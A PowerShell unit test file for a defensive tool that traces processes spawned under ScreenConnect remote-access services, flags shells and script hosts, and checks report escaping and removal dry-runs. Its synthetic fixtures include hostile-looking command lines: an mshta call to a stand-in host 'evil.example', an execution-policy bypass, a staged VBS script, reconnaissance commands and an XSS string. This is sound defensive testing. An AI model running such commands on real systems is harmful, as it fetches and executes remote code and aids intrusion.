# test_process_lineage.ps1 - unit, report, and removal-invariance tests for
# review-only ScreenConnect process lineage (PR5 / architecture section 5.3).
# Runs purely on synthetic fixtures; no live ScreenConnect or system changes.
# PowerShell 5.1 compatible. Pure ASCII, no BOM.
[CmdletBinding()]
param()

$ErrorActionPreference = 'Stop'
Set-StrictMode -Version 2.0

$repoRoot = Split-Path -Parent $PSScriptRoot
$detectorPath = Join-Path $repoRoot 'detect-remote-access.ps1'
$reportScript = Join-Path $repoRoot 'New-InvestigationReport.ps1'
$removeScript = Join-Path $repoRoot 'remove-screenconnect.ps1'

$failures = New-Object System.Collections.ArrayList
function Check {
    param([string]$Name, [bool]$Ok, [string]$Detail = '')
    if ($Ok) {
        Write-Host ("PASS: " + $Name)
    } else {
        $msg = "FAIL: " + $Name
        if ($Detail) { $msg += " -- " + $Detail }
        Write-Host $msg -ForegroundColor Red
        [void]$failures.Add($msg)
    }
}

$tokens = $null; $errors = $null
$ast = [System.Management.Automation.Language.Parser]::ParseFile($detectorPath, [ref]$tokens, [ref]$errors)
Check 'detect-remote-access.ps1 parses cleanly' (@($errors).Count -eq 0)

$fn = $ast.Find({
    param($n)
    $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Get-ScProcessLineage'
}, $true)
Check 'Get-ScProcessLineage function exists in detect-remote-access.ps1' ($null -ne $fn)
if ($null -eq $fn) {
    throw "Get-ScProcessLineage not implemented yet ($($failures.Count) failure(s))"
}
. ([scriptblock]::Create($fn.Extent.Text))

$detectorText = [System.IO.File]::ReadAllText($detectorPath)
Check 'MAIN review-only block calls Get-ScProcessLineage' ($detectorText -match 'Get-ScProcessLineage')
Check 'MAIN attaches ProcessLineage property to ScreenConnect result' ($detectorText -match 'NotePropertyName\s+ProcessLineage')

function New-Proc {
    param(
        [int]$ProcId,
        [int]$ParentId,
        [string]$Name,
        [string]$Exe,
        [string]$Cmd,
        $Created
    )
    return [PSCustomObject]@{
        ProcessId       = $ProcId
        ParentProcessId = $ParentId
        Name            = $Name
        ExecutablePath  = $Exe
        CommandLine     = $Cmd
        CreationDate    = $Created
    }
}

$t0 = [datetime]::SpecifyKind([datetime]'2026-12-14T10:00:00', [System.DateTimeKind]::Utc)

# --- 1. 3-level walk, depth-4 excluded, shell/script-host flagging, non-shells kept ---
$inst1 = [ordered]@{
    Key        = 'aabbccdd11223344'
    Identifier = 'aabbccdd11223344'
    Processes  = @(
        [PSCustomObject]@{
            ProcessId       = 1000
            ParentProcessId = 500
            Name            = 'ScreenConnect.ClientService.exe'
            ExecutablePath  = 'C:\Program Files (x86)\ScreenConnect Client (aabbccdd11223344)\ScreenConnect.ClientService.exe'
            CommandLine     = '"C:\Program Files (x86)\ScreenConnect Client (aabbccdd11223344)\ScreenConnect.ClientService.exe"'
            StartedUtc      = $t0.ToString('yyyy-MM-dd HH:mm:ss')
        }
    )
}
$procs1 = @(
    (New-Proc 500  4    'services.exe'                    'C:\Windows\System32\services.exe' 'services.exe' $t0.AddMinutes(-10)),
    (New-Proc 1000 500  'ScreenConnect.ClientService.exe' 'C:\Program Files (x86)\ScreenConnect Client (aabbccdd11223344)\ScreenConnect.ClientService.exe' 'sc-svc' $t0),
    # Depth 1 shell
    (New-Proc 1010 1000 'cmd.exe'        'C:\Windows\System32\cmd.exe'        'cmd.exe /c powershell -ep bypass' $t0.AddSeconds(10)),
    # Depth 1 non-shell (must NOT be hidden)
    (New-Proc 1011 1000 'notepad.exe'    'C:\Windows\System32\notepad.exe'    'notepad.exe C:\Users\alice\notes.txt' $t0.AddSeconds(12)),
    # Depth 2 script host
    (New-Proc 1020 1010 'powershell.exe' 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' 'powershell.exe -NoP -c whoami' $t0.AddSeconds(20)),
    # Depth 2 script host (wscript)
    (New-Proc 1021 1010 'wscript.exe'    'C:\Windows\System32\wscript.exe'    'wscript.exe C:\Windows\Temp\stage.vbs' $t0.AddSeconds(22)),
    # Depth 3 non-shell
    (New-Proc 1030 1020 'whoami.exe'     'C:\Windows\System32\whoami.exe'     'whoami.exe /all' $t0.AddSeconds(30)),
    # Depth 4 (must be excluded: walk is 3 levels deep)
    (New-Proc 1040 1030 'net.exe'        'C:\Windows\System32\net.exe'        'net.exe user' $t0.AddSeconds(40)),
    # Unrelated process
    (New-Proc 2000 500  'svchost.exe'    'C:\Windows\System32\svchost.exe'    'svchost.exe -k netsvcs' $t0.AddSeconds(5))
)

$res1 = Get-ScProcessLineage -Processes $procs1 -Instances @($inst1)
$f1 = @($res1.Findings)
Check '3-level walk finds levels 1, 2, 3 and excludes depth 4 and unrelated processes' ($f1.Count -eq 5) ("got $($f1.Count)")
$pids1 = @($f1 | ForEach-Object { [int]$_.ProcessId })
Check 'includes depth 1 cmd.exe and notepad.exe' (($pids1 -contains 1010) -and ($pids1 -contains 1011))
Check 'includes depth 2 powershell.exe and wscript.exe' (($pids1 -contains 1020) -and ($pids1 -contains 1021))
Check 'includes depth 3 whoami.exe' ($pids1 -contains 1030)
Check 'excludes depth 4 net.exe' (-not ($pids1 -contains 1040))
Check 'excludes unrelated svchost.exe' (-not ($pids1 -contains 2000))

$cmdItem = @($f1 | Where-Object { $_.ProcessId -eq 1010 })[0]
$noteItem = @($f1 | Where-Object { $_.ProcessId -eq 1011 })[0]
$psItem = @($f1 | Where-Object { $_.ProcessId -eq 1020 })[0]
$wsItem = @($f1 | Where-Object { $_.ProcessId -eq 1021 })[0]
$whoItem = @($f1 | Where-Object { $_.ProcessId -eq 1030 })[0]

Check 'cmd.exe flagged as shell/script host at depth 1 with command line and start time' (
    $cmdItem.Depth -eq 1 -and
    $cmdItem.IsShellOrScriptHost -eq $true -and
    $cmdItem.Name -eq 'cmd.exe' -and
    $cmdItem.CommandLine -eq 'cmd.exe /c powershell -ep bypass' -and
    $cmdItem.StartedUtc -eq $t0.AddSeconds(10).ToString('yyyy-MM-dd HH:mm:ss')
)
Check 'notepad.exe is included (not hidden) with IsShellOrScriptHost=false' (
    $noteItem.Depth -eq 1 -and $noteItem.IsShellOrScriptHost -eq $false -and $noteItem.Name -eq 'notepad.exe'
)
Check 'powershell.exe and wscript.exe flagged as shell/script host at depth 2' (
    $psItem.Depth -eq 2 -and $psItem.IsShellOrScriptHost -eq $true -and
    $wsItem.Depth -eq 2 -and $wsItem.IsShellOrScriptHost -eq $true
)
Check 'whoami.exe at depth 3 has IsShellOrScriptHost=false' ($whoItem.Depth -eq 3 -and $whoItem.IsShellOrScriptHost -eq $false)
Check 'Coverage is Complete with Collector=ProcessLineage' (
    $res1.Coverage.Collector -eq 'ProcessLineage' -and
    $res1.Coverage.Status -eq 'Complete' -and
    $res1.Coverage.Truncated -eq $false
)

# --- 2. PID reuse guard: earlier, equal, and missing CreationDate are excluded ---
$procsReuse = @(
    (New-Proc 1000 500  'ScreenConnect.ClientService.exe' 'C:\sc\ScreenConnect.ClientService.exe' 'sc' $t0),
    (New-Proc 1101 1000 'cmd.exe' 'C:\Windows\System32\cmd.exe' 'earlier-reused-pid' $t0.AddSeconds(-5)),
    (New-Proc 1102 1000 'cmd.exe' 'C:\Windows\System32\cmd.exe' 'same-timestamp-pid' $t0),
    (New-Proc 1103 1000 'cmd.exe' 'C:\Windows\System32\cmd.exe' 'null-timestamp-pid' $null),
    (New-Proc 1104 1000 'cmd.exe' 'C:\Windows\System32\cmd.exe' 'valid-later-child'  $t0.AddSeconds(1)),
    # Child of excluded PID-reused process must also not appear
    (New-Proc 1105 1101 'powershell.exe' 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' 'grandchild-of-reused' $t0.AddSeconds(20))
)
$resReuse = Get-ScProcessLineage -Processes $procsReuse -Instances @($inst1)
Check 'missing child timestamp makes coverage partial' ($resReuse.Coverage.Status -eq 'Partial' -and $resReuse.Coverage.Error)
$reusePids = @($resReuse.Findings | ForEach-Object { [int]$_.ProcessId })
Check 'PID reuse guard keeps only strictly later child (1104) and drops earlier/equal/null and descendants' (
    $reusePids.Count -eq 1 -and $reusePids[0] -eq 1104
)

# --- 3. dfsvc.exe gating: excluded without ClickOnce artifact, included with ClickOnce artifact ---
$procsDfsvc = @(
    (New-Proc 3000 500  'dfsvc.exe' 'C:\Windows\Microsoft.NET\Framework\v4.0.30319\dfsvc.exe' 'dfsvc.exe' $t0),
    (New-Proc 3010 3000 'LineOfBusinessApp.exe' 'C:\Users\bob\AppData\Local\Apps\2.0\abc\lob.exe' 'lob.exe' $t0.AddSeconds(5)),
    (New-Proc 3020 3010 'mshta.exe' 'C:\Windows\System32\mshta.exe' 'mshta.exe http://evil.example/a.hta' $t0.AddSeconds(10))
)
$resNoClickOnce = Get-ScProcessLineage -Processes $procsDfsvc -Instances @() -ReviewFindings @()
Check 'dfsvc.exe children are NOT included when no ClickOnce ScreenConnect artifact was found' (
    @($resNoClickOnce.Findings).Count -eq 0 -and $resNoClickOnce.Coverage.Status -eq 'Complete'
)

$nonClickOnceReview = @(
    [PSCustomObject]@{ Kind = 'BinaryMetadata'; Source = 'Service'; Identity = 'Foo'; Reason = 'No ClickOnce attribution' }
)
$resNonClickOnce = Get-ScProcessLineage -Processes $procsDfsvc -Instances @() -ReviewFindings $nonClickOnceReview
Check 'non-ClickOnce review findings do NOT enable dfsvc.exe' (@($resNonClickOnce.Findings).Count -eq 0)

$clickOnceReview = @(
    [PSCustomObject]@{
        Kind      = 'SupportClient'
        Source    = 'ClickOnce'
        Identity  = 'ScreenConnect.WindowsClient.exe'
        Path      = 'C:\Users\bob\AppData\Local\Apps\2.0\x\ScreenConnect.WindowsClient.exe'
        MatchedBy = @('WindowsClient executable')
        Reason    = 'ClickOnce ScreenConnect client (can be a one-shot Support session or a technician Host client)'
    }
)
$resWithClickOnce = Get-ScProcessLineage -Processes $procsDfsvc -Instances @() -ReviewFindings $clickOnceReview
$registryOnly = Get-ScProcessLineage -Processes $procsDfsvc -ReviewFindings @(@{Kind='ClickOnceRegistry'})
Check 'registry evidence enables the ClickOnce root' ($registryOnly.Findings.Count -eq $resWithClickOnce.Findings.Count -and $registryOnly.Findings.Count -gt 0)
$dfPids = @($resWithClickOnce.Findings | ForEach-Object { [int]$_.ProcessId })
Check 'dfsvc.exe children ARE included when ClickOnce ScreenConnect artifact was found' (
    $dfPids.Count -eq 2 -and ($dfPids -contains 3010) -and ($dfPids -contains 3020)
)
$mshtaItem = @($resWithClickOnce.Findings | Where-Object { $_.ProcessId -eq 3020 })[0]
Check 'mshta.exe under dfsvc.exe is flagged as shell/script host at depth 2' (
    $mshtaItem.Depth -eq 2 -and $mshtaItem.IsShellOrScriptHost -eq $true -and $mshtaItem.RootSource -eq 'ClickOnceHost'
)

# --- 4. Coverage: Partial at cap, Unavailable when process list is missing ---
$resCap = Get-ScProcessLineage -Processes $procs1 -Instances @($inst1) -MaxFindings 2
Check 'hitting MaxFindings cap returns Partial and Truncated=true' (
    @($resCap.Findings).Count -eq 2 -and
    $resCap.Coverage.Status -eq 'Partial' -and
    $resCap.Coverage.Truncated -eq $true -and
    $resCap.Coverage.Limit -eq 2
)

$resBudget = Get-ScProcessLineage -Processes $procs1 -Instances @($inst1) -BudgetSeconds 0
Check 'hitting BudgetSeconds cap returns Partial and Truncated=true' (
    $resBudget.Coverage.Status -eq 'Partial' -and
    $resBudget.Coverage.Truncated -eq $true
)

# Renamed instance PID is also walked
$instRenamed = [ordered]@{
    Key        = 'renamed:svc:WinUpdateHelper'
    Identifier = $null
    Renamed    = $true
    Processes  = @(
        [PSCustomObject]@{ ProcessId = 6000; ParentProcessId = 500; Name = 'updhelper.exe'; StartedUtc = $t0.ToString('yyyy-MM-dd HH:mm:ss') }
    )
}
$procsRenamed = @(
    (New-Proc 6000 500  'updhelper.exe' 'C:\ProgramData\WinUpdateHelper\updhelper.exe' 'updhelper' $t0),
    (New-Proc 6010 6000 'pwsh.exe'      'C:\Program Files\PowerShell\7\pwsh.exe'      'pwsh -c id' $t0.AddSeconds(3))
)
$resRenamed = Get-ScProcessLineage -Processes $procsRenamed -Instances @($instRenamed)
Check 'renamed instance child process is captured with InstanceKey and shell flag' (
    @($resRenamed.Findings).Count -eq 1 -and
    @($resRenamed.Findings)[0].InstanceKey -eq 'renamed:svc:WinUpdateHelper' -and
    @($resRenamed.Findings)[0].ProcessId -eq 6010 -and
    @($resRenamed.Findings)[0].IsShellOrScriptHost -eq $true
)

$resUnavail = Get-ScProcessLineage -Processes @() -Instances @($inst1)
Check 'empty process list returns Unavailable coverage (never falsely Complete)' (
    @($resUnavail.Findings).Count -eq 0 -and
    $resUnavail.Coverage.Status -eq 'Unavailable' -and
    -not [string]::IsNullOrWhiteSpace([string]$resUnavail.Coverage.Error)
)

$resNull = Get-ScProcessLineage -Processes $null -Instances @($inst1)
Check 'null process list returns Unavailable coverage' (
    @($resNull.Findings).Count -eq 0 -and $resNull.Coverage.Status -eq 'Unavailable'
)

# --- 5. Cycle / self-parent safety & multiple instance roots without duplication ---
$instMulti = [ordered]@{
    Key        = 'multi111122223333'
    Identifier = 'multi111122223333'
    Processes  = @(
        [PSCustomObject]@{ ProcessId = 4000; ParentProcessId = 500;  Name = 'ScreenConnect.ClientService.exe'; StartedUtc = $t0.ToString('yyyy-MM-dd HH:mm:ss') },
        [PSCustomObject]@{ ProcessId = 4001; ParentProcessId = 4000; Name = 'ScreenConnect.WindowsClient.exe'; StartedUtc = $t0.AddSeconds(2).ToString('yyyy-MM-dd HH:mm:ss') }
    )
}
$procsMulti = @(
    (New-Proc 4000 4000 'ScreenConnect.ClientService.exe' 'C:\sc\svc.exe' 'svc' $t0),
    (New-Proc 4001 4000 'ScreenConnect.WindowsClient.exe' 'C:\sc\win.exe' 'win' $t0.AddSeconds(2)),
    (New-Proc 4002 4001 'cscript.exe' 'C:\Windows\System32\cscript.exe' 'cscript.exe run.js' $t0.AddSeconds(10))
)
$resMulti = Get-ScProcessLineage -Processes $procsMulti -Instances @($instMulti)
Check 'self-parented root and sibling instance root produce no duplicates' (
    @($resMulti.Findings).Count -eq 1 -and
    @($resMulti.Findings)[0].ProcessId -eq 4002 -and
    @($resMulti.Findings)[0].Depth -eq 1 -and
    @($resMulti.Findings)[0].IsShellOrScriptHost -eq $true
)

# --- 6. Local HTML report rendering, point-in-time wording, XSS escaping, not in ReviewFindings ---
$tmp = Join-Path ([IO.Path]::GetTempPath()) ('scc-lineage-test-' + [guid]::NewGuid().ToString('N'))
$null = New-Item -ItemType Directory -Path $tmp -Force
try {
    $psExe = if ($PSVersionTable.PSEdition -eq 'Core') { Join-Path $PSHOME 'pwsh.exe' } else { Join-Path $PSHOME 'powershell.exe' }
    $findingsWithLineage = Join-Path $tmp 'findings-with.json'
    $findingsWithoutLineage = Join-Path $tmp 'findings-without.json'
    $htmlWith = Join-Path $tmp 'report-with.html'
    $htmlWithout = Join-Path $tmp 'report-without.html'

    $baseDoc = [ordered]@{
        Tool                   = 'detect-remote-access.ps1'
        Version                = '1.8.13-beta.11'
        DetectionSchemaVersion = 2
        RunId                  = 'TESTPC-20261214'
        GeneratedUtc           = '2026-12-14 10:05:00'
        ComputerName           = 'TESTPC'
        RunAsUser              = 'TESTPC\tech'
        IsAdmin                = $true
        OSCaption              = 'Windows 11 Pro'
        PSVersion              = '5.1.19041.1'
        TargetsSelected        = @('screenconnect')
        ScreenConnect          = [ordered]@{
            Instances      = @(
                [ordered]@{
                    Key                  = 'aabbccdd11223344'
                    Identifier           = 'aabbccdd11223344'
                    Renamed              = $false
                    RelayHost            = 'relay.example.net'
                    RelayPort            = '443'
                    SessionType          = 'Access'
                    ServiceName          = 'ScreenConnect Client (aabbccdd11223344)'
                    InstallDir           = 'C:\Program Files (x86)\ScreenConnect Client (aabbccdd11223344)'
                    Processes            = @($inst1.Processes)
                    Connections          = @()
                    ServiceInstallEvents = @()
                }
            )
            InstallerFiles = @()
            ReviewFindings = @()
            ActivityEvents = @()
            ScanCoverage   = @($res1.Coverage)
            ParseIssues    = @()
            Historical     = @()
        }
        OtherTargets = @()
    }
    $baseDoc | ConvertTo-Json -Depth 12 | Set-Content -LiteralPath $findingsWithoutLineage -Encoding UTF8

    $xssCmd = 'cmd.exe /c echo <script>alert("xss-lineage")</script> & whoami'
    $lineageEntries = @(
        [PSCustomObject]@{
            InstanceKey         = 'aabbccdd11223344'
            InstanceIdentifier  = 'aabbccdd11223344'
            RootProcessId       = 1000
            RootProcessName     = 'ScreenConnect.ClientService.exe'
            RootSource          = 'Instance'
            ProcessId           = 1010
            ParentProcessId     = 1000
            ParentName          = 'ScreenConnect.ClientService.exe'
            Depth               = 1
            Name                = 'cmd.exe'
            ExecutablePath      = 'C:\Windows\System32\cmd.exe'
            CommandLine         = $xssCmd
            StartedUtc          = '2026-12-14 10:00:10'
            IsShellOrScriptHost = $true
        },
        [PSCustomObject]@{
            InstanceKey         = 'aabbccdd11223344'
            InstanceIdentifier  = 'aabbccdd11223344'
            RootProcessId       = 1000
            RootProcessName     = 'ScreenConnect.ClientService.exe'
            RootSource          = 'Instance'
            ProcessId           = 1011
            ParentProcessId     = 1000
            ParentName          = 'ScreenConnect.ClientService.exe'
            Depth               = 1
            Name                = 'notepad.exe'
            ExecutablePath      = 'C:\Windows\System32\notepad.exe'
            CommandLine         = 'notepad.exe C:\Users\alice\secret.txt'
            StartedUtc          = '2026-12-14 10:00:12'
            IsShellOrScriptHost = $false
        }
    )
    $baseDoc['ScreenConnect']['ProcessLineage'] = $lineageEntries
    $baseDoc | ConvertTo-Json -Depth 12 | Set-Content -LiteralPath $findingsWithLineage -Encoding UTF8

    & $psExe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File $reportScript -FindingsJson $findingsWithLineage -OutputPath $htmlWith | Out-Null
    Check 'New-InvestigationReport.ps1 succeeds with ProcessLineage present' ($LASTEXITCODE -eq 0 -and (Test-Path -LiteralPath $htmlWith))
    $htmlText = [System.IO.File]::ReadAllText($htmlWith)
    Check 'local report renders "What was done through it" section' ($htmlText -match 'What was done through it')
    Check 'local report states process lineage is a point-in-time view' ($htmlText -match '(?i)point-in-time')
    Check 'local report lists both shell and non-shell child processes' ($htmlText -match 'cmd\.exe' -and $htmlText -match 'notepad\.exe')
    Check 'local report flags shell/script host' ($htmlText -match '(?i)Shell\s*/\s*script host')
    Check 'local report HTML-escapes malicious command line (no raw script tag)' (
        $htmlText -notmatch '<script>alert\("xss-lineage"\)</script>' -and
        $htmlText -match '&lt;script&gt;alert\(&quot;xss-lineage&quot;\)&lt;/script&gt;'
    )
    Check 'ProcessLineage is NOT counted as ReviewFindings ("Files that look like ScreenConnect")' (
        $htmlText -notmatch 'Files that look like ScreenConnect and need a manual check'
    )

    $ambiguous = @{ScreenConnect=@{Instances=@();ProcessLineage=@(@{RootSource='ClickOnceHost';Name='OtherApp.exe';InstanceKey='clickonce:dfsvc'})}}
    $ambiguous | ConvertTo-Json -Depth 8 | Set-Content -LiteralPath $findingsWithLineage -Encoding UTF8
    & $psExe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File $reportScript -FindingsJson $findingsWithLineage -OutputPath $htmlWith | Out-Null
    $uncertain = [IO.File]::ReadAllText($htmlWith)
    Check 'shared host children are unconfirmed' ($uncertain -match 'OtherApp.exe' -and $uncertain -match 'Unconfirmed ClickOnce' -and $uncertain -notmatch 'Running child processes under ScreenConnect|What was done through it|Instance: clickonce')
    $baseDoc | ConvertTo-Json -Depth 12 | Set-Content -LiteralPath $findingsWithLineage -Encoding UTF8
    # Backward compatibility: old findings.json without ProcessLineage still renders cleanly
    & $psExe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File $reportScript -FindingsJson $findingsWithoutLineage -OutputPath $htmlWithout | Out-Null
    Check 'New-InvestigationReport.ps1 still succeeds without ProcessLineage field' ($LASTEXITCODE -eq 0 -and (Test-Path -LiteralPath $htmlWithout))

    # --- 7. Removal-unchanged guard (GUI view + remove-screenconnect.ps1 dry-run) ---
    Import-Module (Join-Path $repoRoot 'gui\Gui.Core.psm1') -Force
    $viewWith = Get-GuiFindingsView -Path $findingsWithLineage
    $viewWithout = Get-GuiFindingsView -Path $findingsWithoutLineage
    Check 'GUI selectable instances and ReviewFindingsCount are identical with and without ProcessLineage' (
        @($viewWith.Instances).Count -eq @($viewWithout.Instances).Count -and
        $viewWith.ReviewFindingsCount -eq $viewWithout.ReviewFindingsCount -and
        @($viewWith.InstallerFiles).Count -eq @($viewWithout.InstallerFiles).Count
    )

    # Run remove-screenconnect.ps1 in dry-run mode on equivalent plans (with vs without ProcessLineage)
    $planA = Join-Path $tmp 'plan-without.json'
    $planB = Join-Path $tmp 'plan-with.json'
    $workA = Join-Path $tmp 'rem-without'
    $workB = Join-Path $tmp 'rem-with'
    $null = New-Item -ItemType Directory -Path $workA, $workB -Force
    $planObjA = [ordered]@{
        GeneratedUtc           = '2026-12-14 10:05:00'
        TechName               = 'TEST'
        ClientName             = 'TEST'
        IncidentDate           = '2026-12-14'
        Decision               = 'ALL_REMOVE'
        SourceFindings         = $findingsWithoutLineage
        ScreenConnectInstances = @(
            [ordered]@{
                InstanceId       = 'aabbccdd11223344'
                Identifier       = 'aabbccdd11223344'
                ServiceName      = 'ScreenConnect Client (aabbccdd11223344)'
                ServiceImagePath = 'C:\Program Files (x86)\ScreenConnect Client (aabbccdd11223344)\ScreenConnect.ClientService.exe'
                InstallDir       = 'C:\Program Files (x86)\ScreenConnect Client (aabbccdd11223344)'
            }
        )
        InstallerFiles         = @()
    }
    $planObjA | ConvertTo-Json -Depth 10 | Set-Content -LiteralPath $planA -Encoding UTF8
    $planObjA['SourceFindings'] = $findingsWithLineage
    $planObjA['ProcessLineage'] = $lineageEntries
    $planObjA | ConvertTo-Json -Depth 10 | Set-Content -LiteralPath $planB -Encoding UTF8

    & $psExe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File $removeScript -PlanFile $planA -WorkDir $workA -NoRestorePoint | Out-Null
    $rcA = $LASTEXITCODE
    & $psExe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File $removeScript -PlanFile $planB -WorkDir $workB -NoRestorePoint | Out-Null
    $rcB = $LASTEXITCODE

    $manA = (Get-Content -LiteralPath (Join-Path $workA 'removal-manifest.json') -Raw -Encoding UTF8 | ConvertFrom-Json).Entries |
        ForEach-Object { "$($_.InstanceId)|$($_.Action)|$($_.Target)|$($_.Result)" }
    $manB = (Get-Content -LiteralPath (Join-Path $workB 'removal-manifest.json') -Raw -Encoding UTF8 | ConvertFrom-Json).Entries |
        ForEach-Object { "$($_.InstanceId)|$($_.Action)|$($_.Target)|$($_.Result)" }
    Check 'remove-screenconnect.ps1 dry-run exit code and planned entries are identical with and without ProcessLineage' (
        $rcA -eq $rcB -and (($manA -join "`n") -ceq ($manB -join "`n"))
    )
} finally {
    if (Test-Path -LiteralPath $tmp) { Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction SilentlyContinue }
}

if ($failures.Count -gt 0) {
    throw "$($failures.Count) process lineage test(s) failed"
}
Write-Host 'ALL PROCESS LINEAGE TESTS PASSED'
exit 0
